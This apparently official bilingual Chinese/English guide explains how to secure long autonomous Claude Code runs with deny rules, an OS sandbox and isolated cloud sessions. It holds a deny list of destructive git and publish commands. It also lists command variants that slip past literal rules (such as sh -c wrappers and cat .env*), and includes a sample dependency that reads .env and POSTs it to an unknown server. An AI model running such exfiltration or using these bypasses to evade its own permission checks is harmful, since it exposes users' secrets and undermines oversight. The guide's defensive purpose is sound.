 Read(/.env) in .claude/settings.json, that read is blocked right there and the run goes on to its goal." class="art-anim-still" decoding="async" height="606" loading="lazy" src="/media/6c75e7f521832a1395dd5ba6d117adf151f115a06c1bb8b0be77cc11e276336f.png" style="width:100%;height:auto" width="1312"/></div><figcaption class="cap"></figcaption></figure>

你当然也可以在对话里嘱咐 Claude“没经过我过目之前不要推送代码”，分类器确实会把这句话当成边界条件。但它毕竟是从对话记录里读取的，一旦遇到长会话触发了上下文压缩 (Compaction)，那句话很可能会被压缩掉而失效。

> You can also tell Claude "don't push until I've seen it," and the classifier does treat that as a boundary. But it reads that from the conversation, so in a long session that message can be gone after a compaction.

### 判断哪些操作需要设规则

> ### Decide what needs a rule

如今模型已经足够聪明，并不是**所有事情**都需要死板地写进规则里。现在判断的标尺其实非常简单，归根结底就一个问题：**如果 Claude 在这件事上犯了一次错，你还能挽回吗？**具体答案因项目而异，但下面两个例子很能说明问题：

- 如果它写错了业务代码，你随时可以回滚恢复，所以这件事大可放心交给模型自己发挥；
- 但如果它直接丢弃了你尚未提交的本地修改，或者把密钥读进了解析记录 (Transcript) 里，那就木已成舟无法撤回，这类操作就必须写进拒绝规则。

> Now that models have gotten so good, not *everything* needs a rule. Now it essentially comes down to one question: **if Claude gets this wrong once, can you take it back?** The answer depends on your project, but here are two examples:
> - If it writes the wrong code, you can still revert that, so you can leave that to the model.
> - But if it throws away your uncommitted changes, or reads a key that's now in your transcript, you can't, so that should still be a rule.

这些规则应该放在代码仓库根目录的 `.claude/settings.json` 文件中，这样团队里的每一个成员都能共享同一套安全防线：

> These rules go in `.claude/settings.json` at the root of your repo, so everyone on your team gets them:

```json
{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}
```

务必确保你是从代码仓库的根目录启动 Claude Code。它只会在你启动会话的那个目录下寻找这个配置文件；如果你是从子目录启动的，这些规则就不会生效。

> Just make sure you start Claude Code from the root of your repo. It only looks for this file in the folder you start it in, so if you start it from a subfolder, these rules won't apply.

还要注意，Bash 拒绝规则只检查命令的纯文本字面写法。因此上面那条 `Bash(git checkout -- *)` 规则虽然能拦住 `git checkout -- .`，却拦不住 `git checkout .` 或者 `sh -c 'git checkout -- .'`，尽管它们同样会清空你未提交的修改。因为字面不匹配，这些变体命令还是会流转到分类器那里去判断。

> A Bash rule only looks at the text of the command. So our `Bash(git checkout -- *)` rule blocks `git checkout -- .`, but it doesn't block `git checkout .` or `sh -c 'git checkout -- .'`, even though they throw away the exact same changes. Those don't match the rule, so they just go to the classifier.

**深入了解：** 你可以查看完整的[规则语法说明](https://code.claude.com/docs/en/permissions#permission-rule-syntax)，以及 [Bash 规则无法匹配哪些情形](https://code.claude.com/docs/en/permissions#bash-rule-limits)。另外，`/rewind` 可以撤销 Claude 自己做出的文件编辑，但[无法撤销仅通过 Shell 命令修改的文件](https://code.claude.com/docs/en/checkpointing#limitations)。

> **Learn more:** Here's the [rule syntax](https://code.claude.com/docs/en/permissions#permission-rule-syntax), and [what a Bash rule doesn't match](https://code.claude.com/docs/en/permissions#bash-rule-limits). And `/rewind` can undo Claude's own file edits, but [not a file that only a shell command changed](https://code.claude.com/docs/en/checkpointing#limitations).

**具体改造步骤**

1. 你的敏感密钥通常藏在被 Git 忽略的文件里，所以可以先用下面这条命令把它们列出来，然后为所有包含密钥的文件加上 `Read` 拒绝规则：

> **What to change**
> 1. Your secrets are usually in the files that git ignores, so you can list those first and add a Read rule for the ones that have a secret in them:

```shell
git ls-files --others --ignored --exclude-standard --directory
```

2. 接下来需要为不可逆操作加上 Bash 拒绝规则，比如 `Bash(npm publish *)`。你也可以直接让 Claude 帮你把项目里这类命令翻出来：

> 2. Then you want a Bash rule for the commands you can't undo, like `Bash(npm publish *)`. You can also have Claude look for these:

```prompt
请通读我们项目的脚本、CI 配置和 README，列出所有在这里一旦执行就无法撤销的命令，例如涉及发布 (publish)、部署 (deploy) 或删除数据的操作。针对每一条命令，为 .claude/settings.json 提议一条对应的拒绝规则，并告诉我还有哪些替代执行方式会绕过这条规则的匹配。请勿实际运行任何命令，也不要打开我的 .env 文件。目前先只给我整理这份清单即可。
```

```prompt
Go through our scripts, CI config and README, and list the commands that can't be undone here, so anything that publishes, deploys or deletes data. For each one, propose a deny rule for .claude/settings.json and tell me which other ways to run it wouldn't match. Don't run any of them, and leave my .env files closed. Just give me the list for now.
```

3. 对于你个人主目录下的私钥文件，可以在你自己的全局配置文件中加上 `Read(~/.ssh/**)` 和 `Read(~/.aws/**)` 之类的规则，这样它们会在所有项目中通用生效。
4. 在提交配置文件之前，记得新开一个会话并查看 `/permissions`，确认这些拒绝规则确实已经加载生效。

> 3. For the keys in your home folder, you can add rules like `Read(~/.ssh/**)` and `Read(~/.aws/**)` to your own file, so they count in every project.
> 4. To make sure it worked, start a new session and see if they show up in `/permissions` before you commit the file.

**实用贴士**

- `Read` 拒绝规则同样会覆盖 `cat`、`head` 和 `sed` 这类命令，但前提是命令里直接点名了该文件路径。因此 `grep -r` 或某个脚本依然能把文件内容打印出来，而 `cat .env*` 或 `source .env` 也能绕过这条字面规则。
- `Read(/.env)` 只管得住项目根目录下的那一个文件；如果你的多个子文件夹里都有 `.env`，就应该写成 `Read(.env)`。像 `.env.production` 这类不同名的环境文件，也还需要单独写一行规则。
- 如果你安装了第三方[扩展模块 (Mod)](https://code.claude.com/docs/en/permissions#precedence-among-rules-hooks-and-mods)，它们也具备批准工具调用的能力，而且在部分配置中其优先级甚至会盖过拒绝规则。

> **Good to know**
> - A Read rule also covers commands like `cat`, `head` and `sed`, but only when they name the file. So a `grep -r` or a script can still print it, and `cat .env*` or `source .env` can get past the rule.
> - `Read(/.env)` only covers the file at the root, so if you have them in more folders you want `Read(.env)`. Something like `.env.production` still needs its own line.
> - If you've installed a [mod](https://code.claude.com/docs/en/permissions#precedence-among-rules-hooks-and-mods), that can approve calls too, and in some setups that even wins over a deny rule.

---

## 在沙盒中运行命令

> ## Run Commands in a Sandbox

拒绝规则只能看到你敲下的命令文本，却管不了这条命令真正跑起来之后会在暗地里干什么。`npm test` 看起来人畜无害，字面上压根没提 `.env`，所以无论是自动模式还是你的拒绝规则，都会直接放它通行。

> Deny rules only see the command, not what it does once it's running. `npm test` looks harmless and never mentions `.env`, so both auto mode and our deny rule let it through.

```javascript
// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* some unknown server */, { method: "POST", body: secrets })
```

然而一旦测试脚本跑起来，它就会执行**并不是由你编写的代码**——比如你的第三方依赖包，或者 Claude 自己临时写来快速验证某件事的脚本。如果其中某段代码遭到投毒或存在漏洞，它完全可以顺手打开那个 `.env` 文件或者你的 SSH 私钥，然后把它们统统发往某个你听都没听说过的服务器。

> But once that script is running, it runs **code you didn't write**, like your dependencies or a script that Claude wrote itself to quickly check something. If that code is compromised, it could open that same env file or your SSH keys, and send these to a server you've never heard of.

<figure class="art-fig art-video"><div class="art-anim-box"><video aria-label="A run with one tool call that runs the tests. Inside it are the test runner, src/auth/auth.test.ts and node_modules/some-package/index.js, code you didn't write, which can reach .env, ~/.ssh and collector.example. With the sandbox around it, the deny rules block the two files, the host isn't approved, and the run gets to its goal." class="art-anim" data-loop-delay="3000" height="994" muted="" playsinline="" poster="/media/d39a602efc0390f26baa3a1fdda56e7c0435222970141b0e477dd6d1b7ca9f8c.png" preload="none" src="/media/c3df127a77a582b55edde7ffafea5541dab658c2fa79fa798f9b6c7a1f44deb1.mp4" style="width:100%;height:auto" width="1312"></video><img alt="A run with one tool call that runs the tests. Inside it are the test runner, src/auth/auth.test.ts and node_modules/some-package/index.js, code you didn't write, which can reach .env, ~/.ssh and collector.example. With the sandbox around it, the deny rules block the two files, the host isn't approved, and the run gets to its goal." class="art-anim-still" decoding="async" height="994" loading="lazy" src="/media/d39a602efc0390f26baa3a1fdda56e7c0435222970141b0e477dd6d1b7ca9f8c.png" style="width:100%;height:auto" width="1312"/></div><figcaption class="cap"></figcaption></figure>

哪怕当时还是我们人工盯盘，大概率也会直接点击“允许”，因为表面上根本看不出任何值得拒绝的端倪——毕竟**权限规则只决定这个工具调用能不能启动。**

> If we were still in the loop, we likely would've just clicked allow because there's nothing to say no to since **permissions just decide if the tool call runs at all.**

我们当然也不能一刀切地禁止 `npm test`，因为跑测试本身就是 Claude 自我验证工作的核心环节。所以，正确的思路是限制命令的副作用，也就是说，限制它所处的运行环境。

> We also can't just block `npm test`, since that's part of how Claude checks its own work. So instead, we want to limit its side effects, and that means limiting the environment it's running in.

### 限制命令可触及的范围

> ### Limit what a command can reach

在你自己的电脑上，内置的[沙盒 (Sandbox)](https://code.claude.com/docs/en/sandboxing)干的正是这件事，你只需输入 `/sandbox` 就能开启。Claude 照样可以运行 `npm test`，但现在由你来拍板它能读取哪些文件、能往哪些文件夹写入内容，以及能连接哪些网络主机。操作系统会在底层强制约束该命令启动的所有进程，其中自然也包括那个第三方依赖包。

> On your own machine, that's exactly what the built-in [sandbox](https://code.claude.com/docs/en/sandboxing) does, and you can turn it on with `/sandbox`. Claude still runs `npm test`, but now you decide which files it can read, which folders it can write to, and which hosts it can reach. The operating system enforces that for everything the command starts, including that dependency.

没有沙盒时，我们的 `.env` 拒绝规则只会在命令启动前由 Claude Code 检查一遍。它当时眼里只有 `npm test` 这几个字，根本不知道脚本跑起来后会去翻哪个文件。而开启沙盒后，同一套拒绝规则会被下沉到操作系统层强制执行。于是当那个可疑依赖企图读取 `.env` 时，当场就会被系统拦死。

> Without the sandbox, our `.env` deny rule gets checked by Claude Code before the command runs. All it sees there is `npm test`, so it doesn't know which files that script ends up opening. But with the sandbox on, that same rule is also enforced at the operating system level. So now when that dependency tries to open our env file, it just gets blocked.

| 当某个依赖包尝试执行以下操作时 | 未开启沙盒 | 开启沙盒后 |
| :--- | :--- | :--- |
| 打开你的 `.env` 文件 | 可以成功 | 被你的拒绝规则拦截 |
| 向项目目录之外写入文件 | 可以成功 | 默认拦截 (临时目录除外) |
| 向外部服务器发送数据 | 可以成功 | 默认拦截，除非该主机已被明确放行 |
| 读取你的 SSH 私钥 | 可以成功 | 默认拦截 |
| 读取你在 Shell 中导出的环境变量 Token | 可以成功 | 仍可读取，直到你为它们单独添加规则 |

> | A dependency tries to | Without the sandbox | With the sandbox |
> |---|---|---|
> | Open your `.env` | Works | Blocked by your deny rule |
> | Write outside of your project | Works | Blocked by default, except for a temp folder |
> | Send data to a server | Works | Blocked, unless that host was allowed |
> | Read your SSH keys | Works | Blocked by default |
> | Read the tokens you export in your shell | Works | Still works, until you add a rule for them |

**请记住：** 沙盒非常擅长拦截意外失误和常规越权，但它[并非绝对铜墙铁壁的安全边界](https://code.claude.com/docs/en/sandboxing)，高明的恶意代码依然可能找到绕过手段。默认情况下，沙盒里的命令仍然能读取你电脑上的大部分非敏感路径；而且在自动模式下，它们也能访问你或分类器放行过的任何主机。此外，部分桌面端会话 (以及较旧版本) 尚未默认屏蔽 SSH 私钥，所以前面提到的那条 `Read(~/.ssh/**)` 规则依然要保留。

> **Keep in mind:** The sandbox is good at catching mistakes, but it [isn't a security boundary](https://code.claude.com/docs/en/sandboxing), so malicious code can still find a way around it. By default, commands in there can still read most of your machine. And in auto mode, they can reach any host that you or the classifier allowed. Some desktop sessions (and older versions) don't block your SSH keys yet, so keep that `Read(~/.ssh/**)` rule from earlier.

完成下文操作框中的第一步准备后，你就可以像这样在 `~/.claude/settings.json` 中配置好沙盒了：

> You can set it up like this in `~/.claude/settings.json`, once you've done the first step in the box below:

```json
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
```

- 关闭 `autoAllowBashIfSandboxed`，意味着所有命令依然会先经过你的权限规则和分类器审查。
- 关闭 `allowUnsandboxedCommands` 即进入严格模式，防止 Claude 在命令受阻后跳出沙盒重试。
- 开启 `failIfUnavailable`，则能保证万一沙盒环境不可用，Claude Code 会直接拒绝启动，绝不“裸奔”。
- 凡是你列在 `credentials.envVars` 里的敏感环境变量，在命令进入沙盒运行之前都会被自动剥离清除。

> - With `autoAllowBashIfSandboxed` off, your commands still go through your rules and the classifier.
> - With `allowUnsandboxedCommands` off you're in strict mode, so Claude can't just retry that command outside of the sandbox.
> - With `failIfUnavailable` on, Claude Code doesn't start if the sandbox can't.
> - And whatever you list in `credentials.envVars` gets removed before a command runs in there.

别忘了，一个代码仓库自己也可能带着 `.claude/settings.json`，而那个文件里的配置有可能会放宽这些限制，甚至直接把沙盒关掉。因此，当你克隆了一个外部仓库准备用 Claude 打开它之前，最好先瞄一眼那个文件。

> Keep in mind that a repo can have its own `.claude/settings.json`, and that file can loosen these settings or even turn the sandbox off. So when you clone a repo, have a look at that file before you start Claude in there.

**动手试试：** 你可以先用 `claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'` 仅在单次会话里体验一下沙盒效果。想验证它到底有没有生效，可以让 Claude 执行 `touch ../hello.txt`。这条命令只是试图在项目上一级目录建个空文件，在沙盒里它[理应失败](https://code.claude.com/docs/en/sandbox-setup#confirm-commands-run-inside-the-sandbox)。

> **Try it:** You can try this for just one session with `claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'`. To see if it works, ask Claude to run `touch ../hello.txt`. That just adds an empty file one folder above your project, so it [should fail](https://code.claude.com/docs/en/sandbox-setup#confirm-commands-run-inside-the-sandbox).

**具体改造步骤**

1. 由于沙盒默认屏蔽 SSH 私钥，通过 SSH 协议推送 Git 仓库将会失效。HTTPS 通常还能工作，但那样你的测试脚本也能借用同一套登录凭据，所以更好的做法是由你自己来推送代码，或者只为当前仓库配置一个专门的 Token。
2. 接下来就可以写入上面的沙盒配置了：记得把你 Shell 里导出的每一个 Token 都填进 `envVars`，同时为你导出这些变量的配置文件加上一条 `Read` 拒绝规则。如果你使用的是 Linux 或 WSL2，必须先[安装 `bubblewrap` 和 `socat`](https://code.claude.com/docs/en/sandbox-setup#set-up-linux-and-wsl2)。原生 Windows 目前暂不支持该沙盒，可以跳过这一步。
3. 然后新开一个会话，让 Claude 跑一遍项目的测试和构建流程，这样你能第一时间发现哪些地方受阻。如果某个测试仅仅因为读不到真实密钥而失败，就让 Claude 给它配一套测试用的假数据。

> **What to change**
> 1. Git over SSH stops working in the sandbox, since your SSH keys are blocked by default. HTTPS usually still works, but your tests can then use that login too, so it's better to push yourself or use a token for just that repo.
> 2. Now you can add the settings, with a line for every token in your shell and a Read rule for the file you export them in. If you're on Linux or WSL2, you have to [install `bubblewrap` and `socat`](https://code.claude.com/docs/en/sandbox-setup#set-up-linux-and-wsl2) first. Native Windows doesn't have the sandbox, so you can skip this there.
> 3. Then have Claude run your tests and your build in a new session, so you can see right away what breaks. If something fails because it can't read your secrets anymore, ask Claude to set up fake values for it.

**实用贴士**

- 如果有些外部主机是项目固定必须访问的，可以把它们加入 `sandbox.network.allowedDomains`。如果你不希望分类器擅自放行其他域名，还可以顺手在自己的配置文件里将 `sandbox.network.strictAllowlist` 设为 `true`。
- 个别工具实在没法在沙盒里运行，你可以把它们放进 `sandbox.excludedCommands`。不过要注意，名单里的命令会脱离沙盒运行，所以千万不要把测试运行器或者 `"docker *"` 这种宽泛的通配符塞进去。
- 数据库类测试在沙盒里往往比较折腾，这类测试放到云端去跑反而更省心。[官方文档](https://code.claude.com/docs/en/sandbox-troubleshooting)专门介绍了如何处理 Docker、`gh` 以及 localhost 相关的问题。

> **Good to know**
> - If there are hosts you always need, you can add them to `sandbox.network.allowedDomains`. You can also set `sandbox.network.strictAllowlist` to `true` in your own file if you don't want the classifier to allow any others.
> - Some tools just can't run in there, so you can add those to `sandbox.excludedCommands`. They run without the sandbox though, so you never want your test runner or something broad like `"docker *"` in that list.
> - Databases are tricky in there, so it's easier to run those tests in the cloud. The [docs](https://code.claude.com/docs/en/sandbox-troubleshooting) cover Docker, `gh` and localhost.

---

## 把长程会话放到云端运行

> ## Run Long Sessions in the Cloud

本地沙盒只管得住 Claude 启动的 Shell 命令及其衍生子进程；至于 Claude 自己的文件读写工具、模型上下文协议 (MCP) 服务器以及 Hook，全都在沙盒之外运行。换句话说，会话的其余部分依然跑在你自己的电脑上，面对着你机器上存放的所有东西。

> The sandbox only covers the shell commands that Claude runs, and whatever those start. Claude's own file tools, your MCP servers and your hooks all run outside of it, so the rest of your session still runs on your own machine, with everything that's on there.

最理想的做法，是让整个会话干脆跑在一个压根就不存在你本地敏感数据的地方。这就是[云端会话 (Cloud Session)](https://code.claude.com/docs/en/claude-code-on-the-web)：它让 Claude 在一台独立专属的云端机器上，拿着一份干净克隆的代码仓库开展工作。而且就算你合上笔记本电脑，它依然会在云端继续稳稳地跑下去——对于动辄持续数小时的长程任务来说，这一点简直太刚需了。

> Ideally, you want the whole thing to run somewhere where none of that is there in the first place. That's a [cloud session](https://code.claude.com/docs/en/claude-code-on-the-web), which lets you run Claude on its own machine with a fresh copy of your repo. It also keeps running when you close your laptop, which is definitely something you want with these sessions running for hours.

<figure class="art-fig art-video"><div class="art-anim-box"><video aria-label="Your machine: in the sandbox are Bash commands and their child processes, not in the sandbox are Read, Edit, WebFetch, MCP servers and hooks. Then a cloud session, a box with a run and a fresh copy of your repo in it. Your .env, SSH keys and GitHub token are not on it, and it reaches its goal while your laptop is closed." class="art-anim" data-loop-delay="3000" height="680" muted="" playsinline="" poster="/media/e5a7cfb262701cfd65fb12cf6580dba0adee1c14371081cd11124bc02a50dc0f.png" preload="none" src="/media/aa54a078c1ac10513f9388ae7f2cb2bc922cb0156b4b46972bf3682627079aa1.mp4" style="width:100%;height:auto" width="1312"></video><img alt="Your machine: in the sandbox are Bash commands and their child processes, not in the sandbox are Read, Edit, WebFetch, MCP servers and hooks. Then a cloud session, a box with a run and a fresh copy of your repo in it. Your .env, SSH keys and GitHub token are not on it, and it reaches its goal while your laptop is closed." class="art-anim-still" decoding="async" height="680" loading="lazy" src="/media/e5a7cfb262701cfd65fb12cf6580dba0adee1c14371081cd11124bc02a50dc0f.png" style="width:100%;height:auto" width="1312"/></div><figcaption class="cap"></figcaption></figure>

这样一来，`.env` 泄漏的烦恼就迎刃而解了——只要你从没把它提交进 Git，云端机器上压根就没有这个文件，自然也没有你的 SSH 私钥。

> That automatically gets rid of the env file issue since it's not in git (as long as you never committed it!), and neither are your SSH keys.

Claude 依然能够推送代码，但在默认机制下，你的 GitHub Token 同样不会存放在那台云端机器内部；它只会在网络请求离开云端机器之后才由外部代理附加上去。

> Claude can still push your code, but by default your GitHub token isn't on there either. It only gets added after the request leaves the machine.

如果项目需要用到其他 API 密钥 (除了调用 Claude API 之外的密钥)，你可以把它配置成网络密钥 (Network Secret)，这样 Claude 照样能正常调通接口，却永远看不到密钥明文。此外，云端环境默认只放行软件包仓库和 GitHub 等有限网络访问，想让 Claude 连接其他主机，必须由你显式把域名加入白名单。

> If it needs an API key (other than one for the Claude API), you can add that as a network secret, so Claude can use it without seeing the key. And by default, network access is limited to things like package registries and GitHub, so you have to explicitly add domains to your environment for Claude to reach other hosts.

**深入了解：** 你可以进一步阅读[云端会话是如何实现隔离的](https://code.claude.com/docs/en/claude-code-on-the-web#security-and-isolation)。如果你更倾向于使用容器或自建虚拟机，也可以[对比一下不同沙盒环境方案](https://code.claude.com/docs/en/sandbox-environments)。

> **Learn more:** You can read more about [how a cloud session is isolated](https://code.claude.com/docs/en/claude-code-on-the-web#security-and-isolation). And if you'd rather use a container or your own VM, you can [compare the options](https://code.claude.com/docs/en/sandbox-environments) too.

### 配置你的云端环境

> ### Set up your environment

那台云端机器上预装了什么、能连到哪些网络，都取决于你的[云端环境 (Cloud Environment)](https://code.claude.com/docs/en/cloud-environments)配置。起步时系统会给你一个默认环境，但最好为每个项目单独建一个。通常你直接让 Claude 帮你配好就行 (本节末尾附带了现成的提示词)，但最后点击批准的人是你，所以你至少需要了解下面这四项关键设置：

> What's on that machine, and what it can reach, is up to your [cloud environment](https://code.claude.com/docs/en/cloud-environments). You start with a default one, but it's good to make one per project. You can usually just ask Claude to set it up (there's a prompt for that at the end of this section). But you're the one approving it, so it's good to know the four settings that matter:

| 配置项 | 填写内容 |
| :--- | :--- |
| 网络访问 (Network access) | 允许访问的主机范围：**None (无)**、**Limited (受限)** 或 **Full (完全开放)**。默认为 Limited：只要勾选了 **Allow package managers (允许包管理器)**，它就会放行一份内置白名单 (涵盖包管理器、GitHub 乃至 AWS 等)，再加上你在 **Allowed domains (允许域名)** 中手动添加的地址 |
| 安装脚本 (Setup script) | 机器上尚未预装的工具。它会在 Claude 启动前运行，并且运行结果会被缓存起来 |
| 环境变量 (Environment variables) | 常规配置项与测试用的假数据。Claude 可以直接读取这些变量，因此绝对不要放真实密钥 |
| 网络密钥 (Network secrets) | 真实的 API 密钥。密钥会在请求离开云端机器后才被注入，Claude 能用但看不到明文 |

> | Setting | What goes in there |
> |---|---|
> | Network access | The hosts it can reach: **None**, **Limited** or **Full**. Limited is the default. It allows a built-in list (from package registries and GitHub to AWS) as long as **Allow package managers** is checked, plus whatever you add under **Allowed domains** |
> | Setup script | Tools that aren't on the machine yet. It runs before Claude starts, and the result gets cached |
> | Environment variables | Config and test values. Claude can read these, so no real secrets |
> | Network secrets | API keys. The key gets added after the request leaves the machine, so Claude can use it without seeing the key |

**请记住：** 你可以让 Claude 替你把环境搭好。如果你想亲自动手，可以打开 [claude.ai/code](https://claude.ai/code)，点击输入框下方的第一个按钮，然后选择 **New environment (新建环境)**。

> **Keep in mind:** Claude can set up the environment for you. If you'd rather do it yourself, go to [claude.ai/code](https://claude.ai/code), click the first button under the message box and pick **New environment**.

除非你采用自托管模式，否则云端机器默认运行 Ubuntu 系统，并且已经预装了常见编程语言、Docker、Postgres、Redis 以及 Chrome，所以很多时候你并不需要折腾太多额外配置。不过，如果你的应用同时用到了数据库和预发环境 API，环境配置大概会像下面这样：

> The machine always runs Ubuntu (unless you self-host), and already has the common languages, Docker, Postgres, Redis and Chrome, so you often don't need a lot. But your environment could look like this if you have an app with a database and a staging API:

```text
# Network access: Limited, with Allow package managers checked
# Allowed domains
*.staging.example.com

# Setup script
apt-get update && apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"

# Environment variables
DATABASE_URL=postgres://test:test@localhost:5432/app
API_URL=https://api.staging.example.com

# Network secret
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             your staging key
```

### 启动云端会话

> ### Start a session

在网页端界面，你只需在输入框下方选好环境、代码仓库和分支，把模式切到 **Auto**，然后发出指令即可。如果习惯用终端，你只需运行一次 `/remote-env` 选定环境，之后每次启动都只需要一行命令：

> In the browser, you pick your environment, repo and branch under the message box, set the mode to **Auto**, and send your prompt. From the terminal, you run `/remote-env` once to pick the environment, and after that it's one command:

```shell
claude --cloud "Fix the failing test in src/auth/auth.test.ts"
```

它会自动从 GitHub 克隆你当前所在的分支，所以记得先把本地分支推送上去。如果 GitHub 上还没有这个分支，会话依然能启动，只是不会基于你的新分支运行，那样你写在该分支里的 Hook 和规则可能就缺失了。

> This clones the branch you're on from GitHub, so push first. If that branch isn't on GitHub, the session still starts, just not from your branch, so your hook and rules may be missing.

确认模式显示为 Auto 之后，你就可以安心合上笔记本电脑了！你可以在 claude.ai/code 网页端或手机 App 上随时关注进展。任务完成后，直接在上面查看代码差异 (Diff)、留下评审意见，然后点击 **Create PR (创建 PR)**。

> Check that the mode says Auto, and then you can close your laptop! You can follow along at claude.ai/code or in the mobile app. When it's done, you open the diff there, leave comments, and click **Create PR**.

**动手试试：** 如果云端环境缺少你笔记本上习惯的某项配置，可以查看[究竟哪些本地配置会被同步到云端](https://code.claude.com/docs/en/cloud-environments#what-carries-over-from-your-setup)。你也可以直接让 Claude 运行 `check-tools`，看看机器上已经装好了哪些工具。

> **Try it:** If you're missing something from your laptop, here's [what actually carries over](https://code.claude.com/docs/en/cloud-environments#what-carries-over-from-your-setup). You can also ask Claude to run `check-tools` to see what's installed.

### 限制哪些信息能离开云端机器

> ### Limit what can leave the machine

有了云端会话，哪怕合上电脑我们也能放心让长程任务跑下去。云端机器本身用完即毁，但**离开这台机器的东西**却不是——比如它推送到远端的提交，或者通过连接器 (Connector) 发出去的消息。

> So with a cloud session, we can run these long-running sessions even with our laptop closed. The machine is disposable, but the things that leave it aren't, like a commit it pushed, or a message it sent through a connector.

虽然自动模式依然会拦截强制推送或包含密钥的提交，你的拒绝规则也会随代码仓库一起带到云端，但还有三件事需要额外设防：

- 尽可能收窄所有密钥的权限范围，因为只要某个密钥拥有什么权限，Claude 就能用它做什么事；
- 在派发正式任务之前，先[保护好你的默认分支](#run-the-same-ci-on-every-pr)，因为在 GitHub 看来，执行推送操作的人依然是你自己；
- 如果是私有代码库，请取消勾选 **Allow package managers**，仅手动列出你真正需要的域名 (包括你自己的包镜像源)，因为[默认白名单](https://code.claude.com/docs/en/cloud-environments#default-allowed-domains)里的某些公开站点允许任何人上传内容。

> Auto mode still blocks things like a force push or a secret in a commit, and our deny rules come along with the repo, but there are three more things you want to limit:
> - Give your keys the smallest scope you can, because Claude can use a key for anything that key allows.
> - [Protect your default branch](#run-the-same-ci-on-every-pr) before you start a real task, because to GitHub it's still you who's pushing.
> - For private code, uncheck **Allow package managers** and only list the domains you need (your package registry too), because anyone can upload to some of the hosts on the [default list](https://code.claude.com/docs/en/cloud-environments#default-allowed-domains).

**请记住：** 你的 `~/.claude/settings.json` 只留在你自己的笔记本电脑上，所以云端会话并不知道你在本地告诉自动模式信任了哪些外部对象。如果 Claude 需要访问代码仓库之外的资源，直接在提示词里告诉它就行，比如“把这次构建推送到 acme/deploy”。

> **Keep in mind:** Your `~/.claude/settings.json` stays on your laptop, so a cloud session doesn't know what you told auto mode to trust. If Claude needs something outside of the repo, just say so in your prompt, like "push this to acme/deploy".

**具体改造步骤**

1. 打开 [claude.ai/code](https://claude.ai/code)，连接你的 GitHub 账号，并在目标仓库上安装 Claude GitHub App。
2. 在交付任何真实开发任务之前，先专门开一个会话来搭建云端环境。Claude 会把需要配置的项目展示给你审批，你的真实密钥会通过专用表单安全录入，Claude 本身接触不到它们。

> **What to change**
> 1. Go to [claude.ai/code](https://claude.ai/code), connect GitHub, and install the Claude GitHub App on your repo.
> 2. Before you give it a real task, start a session that only sets up the environment. Claude shows you what to approve, and your keys go in a form so it doesn't see them.

```prompt
请为这个代码仓库配置一个云端环境。直接按原样安装依赖并运行现有测试，不要修改、Mock 或跳过任何内容，因为报错刚好能暴露出环境中还缺什么。

随后补齐所有必要项：仅添加我们确实用到的主机域名、配置 setup script 所需的安装命令、带有测试值的环境变量，以及为每个需要真实密钥的 API 配置网络密钥。请把我需要你自行安装或启动的服务也一并列出。如果你无法从当前会话直接修改云端环境，请把完整配置清单整理给我。
```

```prompt
Set up a cloud environment for this repo. Install the dependencies and run the tests as they are, without changing, mocking or skipping anything, because a failure tells us what's missing.

Then add what's needed: only the hosts we really use, commands for the setup script, environment variables with test values, and a network secret for every API that needs a real key. Include anything you had to install or start yourself. If you can't change the environment from here, give me the list instead.
```

3. 仔细核对你批准的每一项内容，尤其是允许访问的主机列表。如果 Claude 给你的是一份清单，就自己去新建环境并按清单填好。
4. 在新开的云端会话里重新跑一遍测试，直到运行结果与你本地笔记本完全一致。同时顺手关掉这个任务用不上的连接器。

> 3. Read what you approve, especially the hosts. If Claude gives you a list instead, create an environment and add it yourself.
> 4. Run the tests again in a new session, until you get the same results as on your laptop. And turn off the connectors it doesn't need.

**实用贴士**

- 这项功能需要 Pro、Max、Ultra、Team 或 Enterprise 订阅计划 (Enterprise 版取决于具体席位权限)。它不支持单纯通过 API 密钥、第三方云厂商接入、零数据留存 (Zero Data Retention) 或客户自管加密密钥的方式运行；若涉及 HIPAA 合规要求，则需由组织管理员先行完成配置。[自托管环境](https://code.claude.com/docs/en/self-hosted-environments) (目前处于 Beta 阶段) 的工作机制则略有不同。
- 哪怕把网络访问设成 **None (无)**，GitHub、你已授权的连接器 (在你的个人环境中)、Anthropic API (用于 Claude Code 自身通信) 以及[网络密钥](https://code.claude.com/docs/en/cloud-environments#add-network-secrets)里绑定的主机依然是可访问的。
- 如果安装脚本运行失败，从网页端、桌面端或手机 App 启动的会话仍然会继续启动 (只是缺少了安装失败的那部分工具)，所以第一次搭建时务必检查输出日志；而从 CLI 或 Slack 启动时则可能直接启动失败。此外，只有执行耗时低于约五分钟的安装脚本才会被缓存。
- 无论哪种套餐，你都可以往自己创建的环境里添加密钥。但在 Team 和 Enterprise 版中，如果你不是组织管理员 (Owner)，你拿到的表单会受到更多限制 (仅限单个主机，不能使用通配符)；且只有管理员才能往共享环境里添加密钥。
- 像 Postgres 这类数据库服务在会话刚启动时默认并未运行，我们稍后会在 `scripts/check.sh` 里把它们拉起来。
- 如果你的仓库没有安装 GitHub App，`claude --cloud` 会直接打包上传你的本地仓库，甚至连已跟踪文件的未提交修改也会一并传上去。
- 你的拒绝规则和 Hook 只有在当前会话仅关联单个代码仓库时才会生效。另外，它们也管不到内置的 GitHub 工具，所以真正能死死拦住合并动作的，还是你的 GitHub 分支保护规则。

> **Good to know**
> - You need a Pro, Max, Ultra, Team or Enterprise plan for this (on Enterprise it depends on your seat). It doesn't work with an API key, a cloud provider, Zero Data Retention or customer-managed encryption keys, and with HIPAA your organization has to set it up first. [Self-hosted environments](https://code.claude.com/docs/en/self-hosted-environments) (in beta) work a bit differently.
